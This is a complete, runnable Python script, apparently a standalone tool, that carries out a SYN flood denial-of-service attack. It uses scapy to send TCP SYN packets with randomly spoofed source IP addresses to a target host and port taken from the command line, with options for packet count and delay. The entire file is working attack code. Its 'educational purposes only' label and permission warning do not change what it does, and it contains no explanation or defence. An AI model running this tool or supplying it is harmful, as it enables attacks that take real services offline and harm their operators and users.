#!/usr/bin/env python3
"""
SYN Flood Attack Tool

Demonstrates a SYN flood DDoS attack by sending TCP SYN packets 
with spoofed source IPs to exhaust server resources.

EDUCATIONAL PURPOSES ONLY - Unauthorized use is illegal.
"""

import argparse
import random
import sys
import time

try:
    from scapy.all import IP, TCP, send, RandShort
except ImportError:
    print("Error: scapy required. Install with: pip install scapy")
    sys.exit(1)


def generate_random_ip():
    """Generate random IP address for source spoofing."""
    return ".".join(str(random.randint(1, 254)) for _ in range(4))


def syn_flood(target_ip, target_port, packet_count, delay=0, verbose=True):
    """
    Send SYN flood attack packets to target.
    
    Args:
        target_ip: Target IP address
        target_port: Target port number
        packet_count: Number of SYN packets to send
        delay: Delay between packets (seconds)
        verbose: Print progress messages
    """
    if verbose:
        print(f"[*] Starting SYN flood on {target_ip}:{target_port}")
        print(f"[*] Sending {packet_count} packets...\n")
    
    sent = 0
    start_time = time.time()
    
    for i in range(packet_count):
        # Craft packet with spoofed source IP
        src_ip = generate_random_ip()
        packet = IP(src=src_ip, dst=target_ip) / TCP(
            sport=RandShort(),
            dport=target_port,
            flags="S",
            seq=random.randint(1000, 9000)
        )
        
        send(packet, verbose=0)
        sent += 1
        
        # Progress update every 100 packets
        if verbose and (i + 1) % 100 == 0:
            elapsed = time.time() - start_time
            rate = sent / elapsed if elapsed > 0 else 0
            print(f"[+] Sent {sent} packets ({rate:.0f} pps)")
        
        if delay > 0:
            time.sleep(delay)
    
    elapsed = time.time() - start_time
    if verbose:
        print(f"\n[✓] Attack complete: {sent} packets in {elapsed:.2f}s ({sent/elapsed:.0f} pps)")
    
    return sent


def main():
    parser = argparse.ArgumentParser(
        description="SYN Flood DDoS Attack Tool (Educational)",
        epilog="WARNING: Only use on systems you own or have explicit permission to test."
    )
    
    parser.add_argument("-t", "--target", required=True, help="Target IP address")
    parser.add_argument("-p", "--port", type=int, default=80, help="Target port (default: 80)")
    parser.add_argument("-c", "--count", type=int, default=1000, help="Number of packets (default: 1000)")
    parser.add_argument("-d", "--delay", type=float, default=0, help="Delay between packets (seconds)")
    
    args = parser.parse_args()
    
    try:
        syn_flood(args.target, args.port, args.count, args.delay)
    except PermissionError:
        print("Error: Root privileges required. Run with: sudo python syn_flood.py ...")
        sys.exit(1)
    except KeyboardInterrupt:
        print("\n[!] Attack interrupted")
        sys.exit(0)


if __name__ == "__main__":
    main()
